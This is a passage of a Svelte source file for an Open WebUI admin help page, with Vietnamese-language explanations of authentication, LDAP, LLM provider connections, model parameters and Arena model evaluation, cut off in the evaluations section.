<script lang="ts">
	import { onMount } from 'svelte';

	let selectedSection = 'general';

	const sections = [
		{ id: 'general', title: 'General (Cài đặt Chung)', icon: '⚙️' },
		{ id: 'connections', title: 'Connections (Kết nối)', icon: '🔌' },
		{ id: 'models', title: 'Models (Mô hình AI)', icon: '🤖' },
		{ id: 'evaluations', title: 'Evaluations (Đánh giá)', icon: '📊' },
		{ id: 'tools', title: 'External Tools (Công cụ)', icon: '🔧' },
		{ id: 'documents', title: 'Documents (Tài liệu RAG)', icon: '📄' },
		{ id: 'websearch', title: 'Web Search (Tìm kiếm Web)', icon: '🔍' },
		{ id: 'code', title: 'Code Execution (Chạy Code)', icon: '💻' },
		{ id: 'interface', title: 'Interface (Giao diện)', icon: '🎨' },
		{ id: 'audio', title: 'Audio (Âm thanh)', icon: '🔊' },
		{ id: 'images', title: 'Images (Hình ảnh)', icon: '🖼️' },
		{ id: 'pipelines', title: 'Pipelines (Pipeline)', icon: '⚡' },
		{ id: 'database', title: 'Database (Cơ sở dữ liệu)', icon: '🗄️' }
	];

	const helpContent = {
		general: {
			title: 'General Settings - Cài đặt Chung',
			description: 'Quản lý cài đặt cơ bản của hệ thống Open WebUI',
			sections: [
				{
					title: '🎯 Mục đích',
					content:
						'Cài đặt chung là nơi quản lý các thông số cơ bản của hệ thống như: cập nhật phiên bản, xác thực người dùng, LDAP, JWT token, webhook notifications, Gravatar avatars, và các thiết lập nền tảng khác.'
				},
				{
					title: '📋 Cập nhật & Phiên bản',
					items: [
						{
							name: 'Check for Updates',
							desc: 'Kiểm tra phiên bản Open WebUI mới. Click nút "Check for Update" để xem có bản mới hay không. Nếu có update sẽ hiển thị link GitHub Release để tải về. Khuyến nghị kiểm tra update hàng tháng để có các tính năng mới và bản vá bảo mật.'
						},
						{
							name: 'Changelog',
							desc: 'Xem lịch sử thay đổi giữa các phiên bản. Giúp admin biết được tính năng mới, bug fixes, breaking changes trước khi update.'
						}
					]
				},
				{
					title: '🔐 User Authentication & Authorization',
					items: [
						{
							name: 'Enable New Sign Ups',
							desc: 'Cho phép người dùng tự đăng ký tài khoản mới. Bật khi muốn mở hệ thống cho nhiều user. Tắt sau khi đã tạo đủ tài khoản để tăng bảo mật. Khuyến nghị: Tắt trong môi trường production, chỉ bật khi cần onboard batch user mới.'
						},
						{
							name: 'Default User Role',
							desc: 'Vai trò mặc định cho người dùng mới đăng ký:\n- pending: Chờ admin phê duyệt (bảo mật cao nhất)\n- user: Người dùng thường (có thể chat, không quản trị)\n- admin: Quản trị viên (full quyền)\n\nKhuyến nghị: Chọn "pending" để admin kiểm duyệt thủ công từng tài khoản trước khi kích hoạt. Tránh chọn "admin" để phòng ngừa security breach.'
						},
						{
							name: 'Enable Community Sharing',
							desc: 'Cho phép users chia sẻ prompts, models, tools lên Open WebUI Community. Tắt nếu làm việc với dữ liệu nhạy cảm hoặc muốn giữ nội bộ 100%.'
						},
						{
							name: 'Webhook URL',
							desc: 'URL nhận thông báo khi có sự kiện quan trọng (user mới đăng ký, model error, system alert). Tích hợp với Slack, Discord, Microsoft Teams, hoặc n8n workflow để nhận real-time notifications. Ví dụ: https://hooks.slack.com/services/T00/B00/XXX hoặc http://n8n:5678/webhook/openwebui-alerts'
						}
					]
				},
				{
					title: '🔑 JWT Token & Session',
					items: [
						{
							name: 'JWT Expiration',
							desc: 'Thời hạn token đăng nhập. Cú pháp:\n- "30m": 30 phút\n- "12h": 12 giờ\n- "7d": 7 ngày\n- "30d": 30 ngày\n- "-1": Không hết hạn (không khuyến nghị)\n\nMôi trường bảo mật cao: 1-2 giờ\nMôi trường thông thường: 7-14 ngày\nMôi trường test: 30 ngày hoặc -1\n\nLưu ý: Token hết hạn = user phải đăng nhập lại. Cân nhắc giữa security và user experience.'
						},
						{
							name: 'Session Management',
							desc: 'Quản lý phiên đăng nhập của users. Admin có thể xem active sessions, revoke sessions đáng ngờ, force logout all users khi phát hiện security breach.'
						}
					]
				},
				{
					title: '🌐 LDAP Authentication (Active Directory)',
					items: [
						{
							name: 'Enable LDAP',
							desc: 'Bật/tắt xác thực qua LDAP/Active Directory. Khi bật, nhân viên có thể đăng nhập bằng email công ty (vd: nguyen.van.a@hbcg.vn) thay vì tạo tài khoản riêng. Tự động sync thông tin user từ AD.'
						},
						{
							name: 'LDAP Server Label',
							desc: 'Tên hiển thị cho LDAP server (vd: "HBC Active Directory", "HBCG LDAP"). Hiển thị trên trang đăng nhập để user biết đang dùng server nào.'
						},
						{
							name: 'LDAP Server Host',
							desc: 'Địa chỉ LDAP/AD server. Ví dụ:\n- ldap://192.168.1.10 (không mã hóa - chỉ dùng internal network)\n- ldaps://ad.hbcg.vn (LDAPS port 636, có SSL/TLS - khuyến nghị)\n- ad.hbcg.vn:389 (LDAP chuẩn)\n\nKhuyến nghị: Dùng LDAPS với SSL/TLS certificate để bảo mật.'
						},
						{
							name: 'LDAP Server Port',
							desc: 'Port kết nối LDAP:\n- 389: LDAP không mã hóa\n- 636: LDAPS (SSL/TLS)\n- 3268: Global Catalog (AD multi-domain)\n- 3269: Global Catalog over SSL\n\nKhuyến nghị: Port 636 (LDAPS) cho production.'
						},
						{
							name: 'Application DN (Bind DN)',
							desc: 'Tài khoản LDAP dùng để kết nối và search users. Ví dụ:\n- cn=ldap_reader,ou=Service Accounts,dc=hbcg,dc=vn\n- ldap_reader@hbcg.vn\n- HBCG\\ldap_reader\n\nTài khoản này cần quyền đọc user directory nhưng KHÔNG cần quyền admin. Tạo service account riêng, không dùng tài khoản cá nhân.'
						},
						{
							name: 'Application Password',
							desc: 'Mật khẩu của Application DN account. Lưu encrypted trong database. Khuyến nghị: Dùng password phức tạp, rotate định kỳ 90 ngày, không share với user khác.'
						},
						{
							name: 'Search Base (Base DN)',
							desc: 'Nơi bắt đầu tìm kiếm users trong cây LDAP. Ví dụ:\n- ou=Employees,dc=hbcg,dc=vn (tìm trong OU "Employees")\n- dc=hbcg,dc=vn (tìm trong toàn bộ domain)\n- ou=IT,ou=Employees,dc=hbcg,dc=vn (chỉ tìm trong phòng IT)\n\nNhỏ = nhanh hơn, lớn = cover nhiều user hơn.'
						},
						{
							name: 'User Filter (LDAP Filter)',
							desc: 'Lọc users theo điều kiện. Ví dụ:\n- (objectClass=person): Tất cả users\n- (&(objectClass=person)(memberOf=CN=AI Users,DC=hbcg,DC=vn)): Chỉ users trong group "AI Users"\n- (&(objectClass=person)(!(userAccountControl:1.2.840.113556.1.4.803:=2))): Chỉ enabled accounts\n- (department=IT): Chỉ nhân viên IT\n\nCú pháp LDAP filter: https://ldap.com/ldap-filters/'
						},
						{
							name: 'Use TLS/SSL',
							desc: 'Bật mã hóa TLS khi kết nối LDAP. Bắt buộc nếu LDAP server yêu cầu secure connection. Cần import certificate vào trust store nếu dùng self-signed cert.'
						},
						{
							name: 'Certificate Verification',
							desc: 'Kiểm tra tính hợp lệ của LDAP server certificate:\n- Enabled: An toàn, verify certificate chain\n- Disabled: Chấp nhận mọi cert (chỉ dùng test/dev)\n\nProduction: PHẢI bật để tránh MITM attacks.'
						}
					]
				},
				{
					title: '👤 Gravatar & Profile Pictures',
					items: [
						{
							name: 'Enable Gravatar',
							desc: 'Tự động lấy ảnh đại diện từ Gravatar.com dựa trên email. User không cần upload ảnh. Nếu không có Gravatar, hiển thị avatar mặc định (chữ cái đầu tên).'
						},
						{
							name: 'Default Avatar Style',
							desc: 'Style avatar mặc định khi user chưa có ảnh:\n- Initials: Chữ cái đầu tên (vd: "NA" cho Nguyễn Văn A)\n- Identicon: Hình geometric pattern unique\n- Monsterid: Avatar quái vật cute\n- Wavatar: Avatar sóng biển\n\nKhuyến nghị: Initials cho professional, Monsterid cho casual/fun.'
						}
					]
				},
				{
					title: '💡 Use Cases',
					content: `**Kịch bản 1: Công ty 200 nhân viên tích hợp LDAP**

Không cần tạo tài khoản thủ công, tự động sync từ Active Directory. Setup:
- Enable LDAP: ON
- LDAP Server: ldaps://ad.hbcg.vn:636
- Application DN: cn=openwebui_reader,ou=Service Accounts,dc=hbcg,dc=vn
- Search Base: ou=Employees,dc=hbcg,dc=vn
- User Filter: (&(objectClass=person)(department=IT))
- Enable New Sign Ups: OFF
- Default User Role: pending

Kết quả: Nhân viên IT login bằng email@hbcg.vn, admin duyệt từng người.

**Kịch bản 2: Startup nhỏ, đăng ký tự do**

Cho phép users tự đăng ký, webhook notify Slack khi có user mới:
- Enable New Sign Ups: ON
- Default User Role: user (hoặc pending nếu muốn duyệt)
- Webhook URL: https://hooks.slack.com/services/YOUR/WEBHOOK/URL
- JWT Expiration: 7d
- Enable LDAP: OFF

**Kịch bản 3: High-security environment**

Bảo mật cao nhất:
- Enable New Sign Ups: OFF (admin tạo tài khoản thủ công)
- Default User Role: pending
- JWT Expiration: 2h (force re-login thường xuyên)
- LDAP với TLS: Bắt buộc
- Certificate Verification: ON
- Webhook: Notify mọi login attempts`
				}
			]
		},
		connections: {
			title: 'Connections - Kết nối với LLM Providers',
			description: 'Quản lý kết nối đến OpenAI, Ollama, Azure OpenAI, Google AI, và các nhà cung cấp LLM khác',
			sections: [
				{
					title: '🎯 Mục đích',
					content:
						'Kết nối Open WebUI với các LLM providers (OpenAI, Ollama, Azure, Google, Anthropic, Cohere) để sử dụng models của họ. Mỗi provider có pricing, latency, và capabilities khác nhau. Open WebUI cho phép kết nối nhiều providers cùng lúc để user linh hoạt chọn model phù hợp với task.'
				},
				{
					title: '📋 OpenAI API Connection',
					items: [
						{
							name: 'API Base URL',
							desc: 'Endpoint API của OpenAI. Mặc định: https://api.openai.com/v1\n\nCác trường hợp thay đổi:\n- Azure OpenAI: https://YOUR-RESOURCE.openai.azure.com/\n- OpenAI-compatible proxy: https://your-proxy.com/v1\n- Local OpenAI-compatible server: http://localhost:8000/v1\n\nLưu ý: PHẢI có /v1 ở cuối cho chuẩn OpenAI API.'
						},
						{
							name: 'API Key',
							desc: 'Lấy từ platform.openai.com (mục API Keys). Format: sk-proj-abc123... (project key) hoặc sk-abc123... (user key)\n\nCách tạo:\n1. Đăng nhập platform.openai.com\n2. Settings → API Keys → Create new secret key\n3. Copy ngay (không thể xem lại)\n4. Paste vào đây\n\nBảo mật: KHÔNG share API key, rotate định kỳ, set spending limits trên OpenAI dashboard.'
						},
						{
							name: 'Organization ID (Optional)',
							desc: 'Dùng khi tài khoản OpenAI thuộc nhiều organizations. Lấy từ platform.openai.com/settings/organization. Format: org-abc123...\n\nKhi nào cần:\n- Công ty có nhiều teams, mỗi team 1 org\n- Tách biệt billing giữa các departments\n- Multi-tenant deployment\n\nKhông bắt buộc cho cá nhân/startup nhỏ.'
						},
						{
							name: 'Model Whitelist',
							desc: 'Danh sách models được phép dùng, cách nhau bởi dấu phẩy. Ví dụ:\n- gpt-4o-mini,gpt-4-turbo,gpt-4o\n- gpt-3.5-turbo (chỉ cho phép GPT-3.5)\n\nĐể trống = cho phép tất cả models.\n\nUse case:\n- Giới hạn budget: Chỉ cho dùng gpt-4o-mini (rẻ)\n- Security: Block GPT-4 vision (không cho upload ảnh)\n- Compliance: Chỉ dùng models đã được audit'
						},
						{
							name: 'Enable Streaming',
							desc: 'Hiển thị response từng từ một (như ChatGPT) thay vì đợi toàn bộ response. Khuyến nghị: Bật để UX tốt hơn, user thấy progress thay vì chờ lâu.'
						}
					]
				},
				{
					title: '📋 Ollama Connection (Local/Self-hosted)',
					items: [
						{
							name: 'Ollama Base URL',
							desc: 'Địa chỉ Ollama server. Các trường hợp:\n\n1. Cùng máy với Open WebUI:\n   - http://localhost:11434\n   - http://127.0.0.1:11434\n\n2. Server khác trong LAN:\n   - http://192.168.1.247:11434 (IP tĩnh)\n   - http://ollama-server.local:11434 (hostname)\n\n3. Docker container name:\n   - http://ollama:11434 (nếu cùng docker network)\n\nKiểm tra: curl http://YOUR_URL/api/tags (phải trả về list models)'
						},
						{
							name: 'Pull Models from Ollama Library',
							desc: 'Download models từ ollama.com/library về local server. Models phổ biến:\n\n**Ngôn ngữ tự nhiên:**\n- llama3.1:8b (8GB RAM, tốt, nhanh)\n- llama3.1:70b (70GB RAM, rất tốt, chậm hơn)\n- mistral:7b (7GB RAM, nhanh, good for Vietnamese)\n- qwen2.5:14b (14GB RAM, best for multilingual)\n\n**Coding:**\n- codellama:13b (code generation)\n- deepseek-coder-v2:16b (very good for code)\n- codegemma:7b (Google, fast)\n\n**Vision:**\n- llama3.2-vision:11b (text + image)\n- llava:13b (multimodal)\n\nCách pull: Nhập tên model → click Pull → đợi download (có thể mất 5-60 phút tùy model size và network).'
						},
						{
							name: 'Manage Ollama Models',
							desc: 'Xem danh sách models đã download, xóa models không dùng để giải phóng disk space.\n\nThông tin hiển thị:\n- Model name & size (GB)\n- Modified date (last used)\n- Model ID (SHA256 hash)\n\nXóa models: Click icon trash → confirm. Lưu ý: Không thể undo, phải pull lại nếu muốn dùng.'
						},
						{
							name: 'Model Upload',
							desc: 'Upload custom Ollama models đã tạo bằng Modelfile. Use case:\n- Fine-tuned model cho domain riêng\n- Quantized models từ HuggingFace\n- Custom models với special instructions\n\nFormat: .tar.gz hoặc follow Ollama create instructions.'
						}
					]
				},
				{
					title: '📋 Azure OpenAI',
					items: [
						{
							name: 'Azure Endpoint',
							desc: 'URL từ Azure Portal. Format: https://YOUR-RESOURCE-NAME.openai.azure.com/\n\nCách lấy:\n1. Azure Portal → OpenAI Service → Keys and Endpoint\n2. Copy "Endpoint" URL\n3. Paste vào đây (không cần /v1 ở cuối cho Azure)'
						},
						{
							name: 'API Key',
							desc: 'Lấy từ Azure Portal (Keys and Endpoint section). Azure có 2 keys (Key 1 và Key 2) để rotate an toàn. Dùng 1 trong 2.'
						},
						{
							name: 'API Version',
							desc: 'Version Azure OpenAI API. Ví dụ: 2024-02-15-preview, 2023-12-01-preview\n\nLấy từ: Azure OpenAI API documentation\nKhuyến nghị: Dùng latest stable version (không có "preview" nếu production)'
						},
						{
							name: 'Deployment Name',
							desc: 'Tên deployment bạn tạo trong Azure. VD: "gpt-4-deployment", "gpt35-turbo-deployment"\n\nLưu ý Azure: Deployment name ≠ model name. Bạn tự đặt tên deployment khi deploy model trong Azure Portal.'
						}
					]
				},
				{
					title: '📋 Google AI (Gemini)',
					items: [
						{
							name: 'API Key',
							desc: 'Lấy từ aistudio.google.com (Google AI Studio). Click "Get API Key" → Create API key.\n\nModels available:\n- gemini-pro: Text generation\n- gemini-pro-vision: Text + Image\n- gemini-1.5-pro: Longest context (2M tokens!)\n- gemini-1.5-flash: Fastest, cheapest'
						},
						{
							name: 'Enable Gemini Models',
							desc: 'Bật/tắt Google Gemini models trong dropdown. Tắt nếu không dùng để UI gọn hơn.'
						}
					]
				},
				{
					title: '💡 Use Cases',
					content: `**Kịch bản 1: Hybrid deployment (OpenAI + Ollama)**

OpenAI cho tasks phức tạp, Ollama cho simple/offline:
- OpenAI: gpt-4o (research, analysis, creative writing)
- Ollama: llama3.1:8b (basic Q&A, summarization, offline work)

Lợi ích:
- Tiết kiệm $100-300/tháng chi phí OpenAI
- Đảm bảo privacy cho dữ liệu nhạy cảm (dùng Ollama)
- Uptime tốt hơn (Ollama local luôn available)

**Kịch bản 2: Multi-region với Azure**

Công ty global, cần comply với data residency:
- Azure US East: Cho users ở US
- Azure EU West: Cho users ở EU (GDPR compliant)
- Azure Southeast Asia: Cho users ở VN/APAC

Setup multiple Azure connections, user auto-routed based on location.

**Kịch bản 3: Cost optimization**

Budget $500/tháng, 100 users:
- Default model: gpt-4o-mini (rẻ, $0.15/1M tokens)
- Power users (5 người): gpt-4o ($5/1M tokens)
- Bulk tasks: llama3.1 Ollama local (free)

Model whitelist per user role để control spending.`
				}
			]
		},
		models: {
			title: 'Models - Quản lý Mô hình AI',
			description: 'Cấu hình, ẩn/hiện, set default, fine-tune parameters cho các AI models',
			sections: [
				{
					title: '🎯 Mục đích',
					content:
						'Quản lý danh sách models có thể dùng trong Open WebUI: hiển thị/ẩn models, set default model, cấu hình parameters (temperature, top_p, max tokens), custom system prompts, và phân quyền models theo user roles.'
				},
				{
					title: '📋 Model Management Basics',
					items: [
						{
							name: 'Default Model',
							desc: 'Model mặc định khi user tạo chat mới hoặc chưa chọn model cụ thể. Ví dụ:\n- gpt-4o-mini: Nhanh, rẻ ($0.15/1M input tokens), good balance\n- gpt-4o: Best quality, đắt hơn ($5/1M input tokens)\n- llama3.1:8b: Free (Ollama local), offline, privacy\n\nCách chọn:\n- Startup/budget limited: gpt-4o-mini hoặc llama3.1:8b\n- Enterprise/quality focus: gpt-4o\n- High security: Ollama local models only'
						},
						{
							name: 'Hide/Show Models',
							desc: 'Ẩn models không dùng để UI gọn gàng, tránh user chọn nhầm model cũ/kém hơn. Ví dụ:\n\nẨn:\n- gpt-3.5-turbo (sau khi có gpt-4o-mini rẻ hơn và tốt hơn)\n- text-davinci-003 (deprecated)\n- Models test/experimental\n\nHiện:\n- Latest production models\n- Models team đang actively use\n\nLưu ý: Hide ≠ delete. Model vẫn available via API, chỉ không hiện dropdown UI.'
						},
						{
							name: 'Model Ordering',
							desc: 'Sắp xếp thứ tự models trong dropdown. Drag & drop để reorder. Khuyến nghị:\n\n1. Default model (top)\n2. Recommended models\n3. Specialized models (code, vision)\n4. Legacy models (bottom)\n\nUser experience: Models hay dùng nhất ở top để dễ chọn.'
						},
						{
							name: 'Model Filter by User Role',
							desc: 'Phân quyền models theo vai trò:\n\n- Admin: All models\n- Power users: GPT-4o, GPT-4-turbo, Claude Opus\n- Regular users: GPT-4o-mini, Llama3.1\n- Guest/trial: Llama3.1 local only (không tốn tiền)\n\nPrevent overspending: Regular users không thể chọn GPT-4o đắt.'
						}
					]
				},
				{
					title: '⚙️ Model Parameters (Advanced)',
					items: [
						{
							name: 'Temperature (0.0 - 2.0)',
							desc: 'Kiểm soát mức độ "sáng tạo" vs "chính xác":\n\n0.0-0.3: Deterministic, chính xác cao\n  - Use case: Code generation, data extraction, factual Q&A\n  - Ví dụ: "Parse this JSON", "Extract names from text"\n\n0.4-0.7: Balanced (default)\n  - Use case: General chat, tutoring, explanations\n  - Ví dụ: Normal conversations\n\n0.8-1.2: Creative\n  - Use case: Writing, brainstorming, marketing copy\n  - Ví dụ: "Write a creative story", "Brainstorm product names"\n\n1.3-2.0: Very creative, less predictable\n  - Use case: Experimental writing, art prompts\n  - Lưu ý: Có thể hallucinate nhiều\n\nKhuyến nghị: 0.7 cho đa số use cases'
						},
						{
							name: 'Top P (0.0 - 1.0)',
							desc: 'Nucleus sampling - giới hạn từ candidates. Top P hoạt động khác Temperature:\n\n0.1: Very conservative, chỉ xét 10% most likely tokens\n  - Use case: Technical documentation, legal text\n\n0.5: Moderate filtering\n  - Use case: Business writing\n\n0.9: Balanced (default)\n  - Use case: Normal conversations\n\n0.95-1.0: Allow more diversity\n  - Use case: Creative writing\n\nLưu ý: Đừng set cả Temperature cao VÀ Top P cao (quá random). Chọn 1:\n- Temperature=0.8, Top P=1.0\n- Temperature=1.0, Top P=0.9'
						},
						{
							name: 'Max Tokens (Response Length)',
							desc: 'Giới hạn độ dài response (1 token ≈ 0.75 từ tiếng Anh, ≈ 0.5 từ tiếng Việt). Ví dụ:\n\n256 tokens: Short answers (50-70 từ tiếng Việt)\n  - Use case: Quick Q&A, chatbot responses\n\n512 tokens: Medium paragraphs\n  - Use case: Explanations, summaries\n\n1024-2048 tokens: Long responses\n  - Use case: Essays, detailed analysis\n\n4096-8192 tokens: Very long\n  - Use case: Document generation, long-form content\n\nMax limits:\n- gpt-4o-mini: 16,385 output tokens\n- gpt-4o: 16,385 output tokens\n- gpt-4-turbo: 4,096 output tokens\n- claude-3.5-sonnet: 8,192 output tokens\n\nCost tip: Shorter max tokens = save money (billed per token)'
						},
						{
							name: 'Frequency Penalty (-2.0 to 2.0)',
							desc: 'Giảm lặp từ/cụm từ. Dương = phạt lặp lại, Âm = khuyến khích lặp.\n\n0.0: No penalty (default)\n\n0.5-1.0: Moderate penalty\n  - Use case: Tránh lặp từ trong creative writing\n  - Ví dụ: Không lặp "furthermore", "moreover" liên tục\n\n1.0-2.0: Strong penalty\n  - Use case: Generate diverse outputs\n  - Lưu ý: Có thể làm văn bản kém tự nhiên\n\nKhuyến nghị: 0.0-0.6 cho most cases'
						},
						{
							name: 'Presence Penalty (-2.0 to 2.0)',
							desc: 'Khuyến khích nói về topics mới. Dương = encourage new topics, Âm = stay on topic.\n\n0.0: No penalty (default)\n\n0.5-1.0: Moderate\n  - Use case: Brainstorming, explore multiple angles\n\n1.0-2.0: Strong\n  - Use case: Creative divergent thinking\n  - Lưu ý: Có thể đi lạc chủ đề\n\nSo với Frequency Penalty:\n- Frequency: Tránh lặp TỪ\n- Presence: Tránh lặp Ý TƯỞNG\n\nKhuyến nghị: 0.0 cho most cases, 0.6 cho creative tasks'
						},
						{
							name: 'Seed (Optional)',
							desc: 'Số random seed để có deterministic outputs. Cùng prompt + seed = cùng response.\n\nUse case:\n- A/B testing prompts (so sánh công bằng)\n- Reproducible research\n- Debugging (repeat exact output)\n- Compliance/audit (cần replicate responses)\n\nVí dụ: Seed=42 luôn cho cùng 1 response với cùng prompt.\n\nLưu ý: Không phải models nào cũng support seed (OpenAI có, một số không).'
						}
					]
				},
				{
					title: '📝 System Prompts (Model Instructions)',
					items: [
						{
							name: 'Global System Prompt',
							desc: 'System prompt áp dụng cho TẤT CẢ models. Ví dụ:\n\n"You are a helpful assistant specialized in Vietnamese language and Vietnamese business context. Always provide answers in Vietnamese unless asked otherwise. Cite sources when making factual claims."\n\nUse case:\n- Enforce company tone of voice\n- Security instructions (không share confidential data)\n- Output format requirements (always use markdown)\n- Language preference (Vietnamese first)'
						},
						{
							name: 'Per-Model System Prompt',
							desc: 'Override system prompt cho từng model cụ thể. Ví dụ:\n\ngpt-4o:\n  "You are an expert business analyst..."\n\ncodellama:13b:\n  "You are a senior software engineer. Write clean, well-documented code. Follow PEP-8 for Python."\n\nUse case:\n- Specialized models cần specialized instructions\n- Different personas cho different models\n- A/B test prompts'
						},
						{
							name: 'User-Override System Prompt',
							desc: 'Cho phép users tự custom system prompt cho chats của họ. Ví dụ user có thể set:\n\n"Act as a Python tutor. Explain concepts simply with code examples."\n\nTắt tính năng này nếu muốn enforce corporate prompts (users không thể override).'
						}
					]
				},
				{
					title: '🤖 Model Types & Use Cases',
					items: [
						{
							name: 'Chat Models (General Purpose)',
							desc: 'Models tối ưu cho chat/conversation:\n\n**OpenAI:**\n- gpt-4o: Best overall ($5/1M in, $15/1M out)\n- gpt-4o-mini: Best value ($0.15/1M in, $0.60/1M out)\n- gpt-4-turbo: Previous gen, still good\n\n**Anthropic:**\n- claude-3.5-sonnet: Very good, long context (200K)\n- claude-3-opus: Best for complex reasoning\n- claude-3-haiku: Fastest, cheapest\n\n**Open Source (Ollama):**\n- llama3.1:8b/70b: Meta, very good quality\n- mistral:7b: Fast, good for Vietnamese\n- qwen2.5:14b: Best multilingual, Chinese company\n\nUse case: General chat, Q&A, tutoring, analysis'
						},
						{
							name: 'Code Models (Programming)',
							desc: 'Models chuyên code generation/debugging:\n\n**OpenAI:**\n- gpt-4o: Also excellent for code\n- gpt-4-turbo: Good code understanding\n\n**Open Source:**\n- codellama:13b/34b: Meta, specialized for code\n- deepseek-coder-v2:16b: Very good, Chinese\n- codegemma:7b: Google, fast\n- qwen2.5-coder:7b: Latest, excellent\n\nCapabilities:\n- Code completion\n- Bug fixing\n- Code review\n- Algorithm explanation\n- Convert between languages\n\nBest for: Software development, DevOps automation'
						},
						{
							name: 'Vision Models (Multimodal)',
							desc: 'Models nhận input text + images:\n\n**Commercial:**\n- gpt-4o: Best vision + reasoning\n- gpt-4-turbo: Good vision\n- claude-3.5-sonnet: Excellent vision\n- gemini-1.5-pro: Very good, long context\n\n**Open Source:**\n- llama3.2-vision:11b: Meta, free\n- llava:13b/34b: Good quality\n\nUse cases:\n- OCR (đọc text từ ảnh)\n- Diagram understanding\n- Photo analysis\n- UI/UX design feedback\n- Document Q&A (PDF with images)\n\nVí dụ: Upload ảnh biểu đồ → hỏi "Explain this chart"'
						},
						{
							name: 'Embedding Models (RAG)',
							desc: 'Models chuyển text thành vectors cho similarity search:\n\n**OpenAI:**\n- text-embedding-3-small: 512 dims, fast, cheap ($0.02/1M tokens)\n- text-embedding-3-large: 3072 dims, best quality ($0.13/1M tokens)\n- text-embedding-ada-002: Legacy, still OK\n\n**Open Source:**\n- nomic-embed-text: Free, good quality\n- mxbai-embed-large: Multilingual, excellent\n- bge-large: Chinese, very good\n\nDùng cho:\n- RAG (Retrieval-Augmented Generation)\n- Semantic search\n- Document similarity\n- Clustering documents\n\nKhông dùng trực tiếp, gọi via RAG pipeline.'
						}
					]
				},
				{
					title: '💡 Use Cases Chi Tiết',
					content: `**Kịch bản 1: Software development team**

Models setup:
- Default: gpt-4o-mini (chat, Q&A, light coding)
- Code-specific: deepseek-coder-v2:16b Ollama (free!)
- Review: gpt-4o (complex architecture questions)

Parameters:
- Code generation: Temperature=0.2, Top P=0.95
- Code review: Temperature=0.0 (deterministic)
- Documentation: Temperature=0.7

System prompts:
- Code models: "Write clean, well-documented code. Include docstrings and type hints. Follow team style guide."
- Review: "Act as senior engineer. Point out bugs, security issues, and suggest optimizations."

Budget: $150/month (mostly gpt-4o-mini + free Ollama)

**Kịch bản 2: Content marketing team**

Models:
- Default: claude-3.5-sonnet (creative writing, long-form)
- Brainstorming: gpt-4o (diverse ideas)
- Quick edits: gpt-4o-mini

Parameters:
- Creative writing: Temperature=0.9, Presence Penalty=0.6
- SEO content: Temperature=0.7
- Proofreading: Temperature=0.0

System prompt:
- "You are a creative marketing writer for a Vietnamese tech company. Write engaging, clear content that resonates with Vietnamese millennials. Always maintain professional yet friendly tone."

Budget: $400/month (heavy GPT-4o + Claude usage)

**Kịch bản 3: Customer support (cost-optimized)**

Models:
- Default: llama3.1:8b Ollama (free, privacy)
- Escalation: gpt-4o-mini (complex queries)
- Fallback: gpt-4o (very rare, critical issues)

Parameters:
- Support: Temperature=0.3 (factual, consistent)
- Max tokens: 512 (short answers preferred)

System prompt:
- "You are a helpful customer support agent for [Company]. Answer questions based on our knowledge base. If unsure, say 'Let me connect you with a human agent' instead of guessing."

Model filter:
- Support agents: llama3.1 + gpt-4o-mini
- Supervisors: + gpt-4o
- Admins: All models

Budget: $50/month (mostly free Ollama, minimal GPT-4o-mini)

**Kịch bản 4: Research institution (privacy-first)**

Models:
- ONLY Ollama local models (zero data sent to cloud)
- llama3.1:70b (main - requires 64GB RAM server)
- mistral:7b (secondary - lighter)
- codellama:34b (code analysis)

Why:
- Sensitive research data, cannot use cloud APIs
- GDPR/HIPAA compliance
- Full data sovereignty

Infrastructure:
- Self-hosted Ollama on GPU server
- No internet access for AI workloads
- Audit logs for all queries

Budget: $0/month API (one-time $8K GPU server cost)`
				}
			]
		},
		evaluations: {
			title: 'Evaluations - Đánh giá & So sánh Models',
			description: 'Arena Mode cho A/B testing models, voting, và statistics để chọn model tối ưu',
			sections: [
				{
					title: '🎯 Mục đích',
					content:
						'Arena Mode cho phép so sánh 2 models cùng lúc (blind A/B testing) để đánh giá model nào tốt hơn cho use cases của bạn. Dựa trên human evaluation (users vote), không phải automated metrics. Giúp quyết định: Dùng GPT-4o hay Claude? OpenAI hay Ollama? Model nào best value for money?'
				},
				{
					title: '📊 Arena Mode Configuration',
					items: [
						{
							name: 'Enable Arena Mode',
							desc: 'Bật tính năng Arena trong Admin Settings → Evaluations. Khi bật, users sẽ thấy "Arena" option trong chat interface bên cạnh model selector.'
						},
						{
							name: 'Add Arena Models',
							desc: 'Chọn 2 models để so sánh blind test. Ví dụ:\n\n**Commercial vs Commercial:**\n- gpt-4o vs claude-3.5-sonnet\n- gpt-4o-mini vs gemini-1.5-flash\n\n**Commercial vs Open Source:**\n- gpt-4o-mini vs llama3.1:8b\n- claude-3-haiku vs mistral:7b\n\n**Open Source vs Open Source:**\n- llama3.1:70b vs qwen2.5:32b\n- codellama:34b vs deepseek-coder-v2:16b\n\nLưu ý: Arena sẽ ẨN tên models, hiển thị "Model A" và "Model B" randomly để tránh bias.'
						},
						{
							name: 'Arena Session Settings',
							desc: 'Cấu hình arena session:\n\n- Session duration: Bao lâu (7 days, 30 days, indefinite)\n- Minimum votes per matchup: Tối thiểu bao nhiêu votes mới có ý nghĩa thống kê (khuyến nghị: 30-50)\n- Participant filter: All users, specific roles, random sample\n- Task categories: Label votes theo task type (coding, creative, analysis, etc.)\n\nKhuyến nghị: Run arena 14 ngày, target 50+ votes/matchup'
						},
						{
							name: 'Voting Interface',
							desc: 'Sau mỗi response, user vote:\n\n1. ⬅️ Model A is better (Model A thắng)\n2. ➡️ Model B is better (Model B thắng)\n3. 🤝 Tie - Both are equally good (Hòa)\n4. 👎 Both are bad (Cả 2 đều tệ)\n\nUser có thể add comment giải thích lý do vote (optional nhưng rất valuable).\n\nLưu ý: Chỉ sau khi vote, model names mới được reveal.'
						}
					]
				},
				{
					title: '📈 Statistics & Analytics',
					items: [
						{
							name: 'Win Rate Statistics',
							desc: 'Xem thống kê tổng thể:\n\n- Overall win rate: gpt-4o: 62%, claude-3.5-sonnet: 38%\n- By task type:\n  * Coding: gpt-4o 55%, claude 45%\n  * Creative writing: gpt-4o 48%, claude 52%\n  * Analysis: gpt-4o 70%, claude 30%\n- By user segment:\n  * Developers: gpt-4o 58%, claude 42%\n  * Marketing: gpt-4o 50%, claude 50%\n\nInsight: Claude tốt hơn cho creative, GPT-4o tốt hơn cho analysis.'
						},
						{
							name: 'Response Quality Metrics',
